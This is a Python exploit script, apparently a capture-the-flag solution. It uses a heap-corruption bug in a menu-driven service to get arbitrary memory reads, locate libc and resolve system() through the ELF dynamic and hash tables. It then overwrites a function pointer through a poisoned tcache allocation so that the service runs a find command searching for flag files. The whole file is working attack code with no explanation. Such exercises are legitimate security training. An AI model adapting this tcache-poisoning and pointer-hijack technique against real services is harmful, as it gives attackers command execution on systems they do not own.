#!/usr/bin/env python3
"""Resolve libc system() in-memory, then use the controlled emit hook to read /flag*."""
import struct

from arbitrary_read import EMIT, MemoryReader, p64, command, read_exact


def native_ptr(base: int, value: int) -> int:
    """DT_* pointer values may be relative or relocated, depending on loader."""
    return value if value >= base else base + value


def libc_base(reader: MemoryReader) -> int:
    pointers = struct.unpack("<4Q", reader.read(0x404020, 0x20))
    start = next(value for value in pointers if value >> 40) & ~0xFFF
    for page in range(start, start - 0x1000000, -0x1000):
        if reader.read(page, 4) == b"\x7fELF":
            return page
    raise RuntimeError("libc ELF header not found")


def system_address(reader: MemoryReader, base: int) -> int:
    header = read_exact(reader, base, 0x40)
    phoff = struct.unpack_from("<Q", header, 0x20)[0]
    phentsize, phnum = struct.unpack_from("<HH", header, 0x36)
    phdrs = read_exact(reader, base + phoff, phentsize * phnum)
    dynamic = None
    for offset in range(0, len(phdrs), phentsize):
        p_type = struct.unpack_from("<I", phdrs, offset)[0]
        if p_type == 2:  # PT_DYNAMIC
            p_vaddr = struct.unpack_from("<Q", phdrs, offset + 0x10)[0]
            p_filesz = struct.unpack_from("<Q", phdrs, offset + 0x20)[0]
            dynamic = read_exact(reader, base + p_vaddr, p_filesz)
            break
    if dynamic is None:
        raise RuntimeError("PT_DYNAMIC not found")

    tags = {}
    for offset in range(0, len(dynamic), 16):
        tag, value = struct.unpack_from("<QQ", dynamic, offset)
        if tag == 0:
            break
        tags[tag] = value
    strtab = native_ptr(base, tags[5])       # DT_STRTAB
    symtab = native_ptr(base, tags[6])       # DT_SYMTAB
    hash_table = native_ptr(base, tags[4])   # DT_HASH (SysV)
    bucket_count, _ = struct.unpack("<II", read_exact(reader, hash_table, 8))

    def sysv_hash(name: bytes) -> int:
        value = 0
        for byte in name:
            value = (value << 4) + byte
            high = value & 0xF0000000
            if high:
                value ^= high >> 24
            value &= ~high
        return value

    target = b"system"
    hashed = sysv_hash(target)
    index = struct.unpack("<I", read_exact(reader, hash_table + 8 + 4 * (hashed % bucket_count), 4))[0]
    chains = hash_table + 8 + 4 * bucket_count
    while index:
        symbol = read_exact(reader, symtab + 24 * index, 24)
        name_offset, _, _, _, value, _ = struct.unpack("<IBBHQQ", symbol)
        name = read_exact(reader, strtab + name_offset, len(target) + 1)
        if name == target + b"\0":
            return base + value
        index = struct.unpack("<I", read_exact(reader, chains + 4 * index, 4))[0]
    raise RuntimeError("system symbol not found in SysV hash table")


def main() -> None:
    reader = MemoryReader()
    try:
        # Slot 2 remains allocated and provides stable storage for the command.
        probe = b"find / -path /proc -prune -o -path /sys -prune -o -iname '*flag*' -print 2>/dev/null"
        command(reader.sock, "write 2 128", probe.ljust(128, b"\0"))
        # slot 3 is a freed tcache entry whose fd is the prior slot 1 buffer.
        raw = command(reader.sock, "print 3")
        start = raw.index(b"::: ") + 4
        slot1_buffer = struct.unpack("<Q", raw[start:start + 8])[0]
        slot2_buffer = slot1_buffer + 0x30
        base = libc_base(reader)
        system = system_address(reader, base)
        print(f"libc={base:#x} system={system:#x} command={slot2_buffer:#x}")
        # Slot 7's poisoned allocation still overlaps slot 0's metadata.
        command(reader.sock, "write 7 32", p64(system) + p64(slot2_buffer) + p64(0) + p64(0))
        output = command(reader.sock, "print 0")
        print(output.decode("latin-1", errors="replace"), end="")
    finally:
        reader.close()


if __name__ == "__main__":
    main()
